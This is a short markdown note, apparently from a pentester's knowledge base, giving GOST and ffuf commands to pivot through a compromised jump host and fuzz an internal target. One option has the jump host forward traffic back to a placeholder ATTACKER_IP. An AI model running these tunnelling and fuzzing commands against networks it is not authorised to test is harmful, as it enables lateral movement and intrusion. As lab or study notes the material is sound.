---
tags:
  - network
  - pivoting
  - gost
  - ffuf
---
# GOST + ffuf Pivoting Example

Example workflow for pivoting through a compromised `jump` host (port `1337`) to fuzz an internal `target` host (port `1338`).

## Option 1: Directly on the Jump Host (Docker)
1. Check the jump host's IP address:
```bash
hostname -i
```
2. Start a local SOCKS5 listener on port `1338`:
```bash
gost -L socks://:1338
```
3. Run `ffuf` through the proxy (check `/etc/hosts` or internal network configs to find `TARGET_IP`):
```bash
ffuf -w fuzz.txt -u http://TARGET_IP/FUZZ -x socks5://127.0.0.1:1338 -fc 403
```

## Option 2: Reverse Forwarding to Your Attacker Machine (No Docker)
1. On your **attacker machine** (Arch Linux), start the listener:
```bash
./gost -L socks://:1338
```
2. On the **jump host**, forward traffic back to your machine:
```bash
./gost -F socks://<ATTACKER_IP>:1338
```
3. On your **attacker machine**, run `ffuf` through the local SOCKS5 proxy:
```bash
ffuf -w fuzz.txt -u [http://172.22.0.3/FUZZ](http://172.22.0.3/FUZZ) -x socks5://127.0.0.1:1338 -fc 403
```

## Related
- [[Tunneling - Meterpreter portfwd, Socat & GOST]]
- [[Pivoting - Core Concepts]]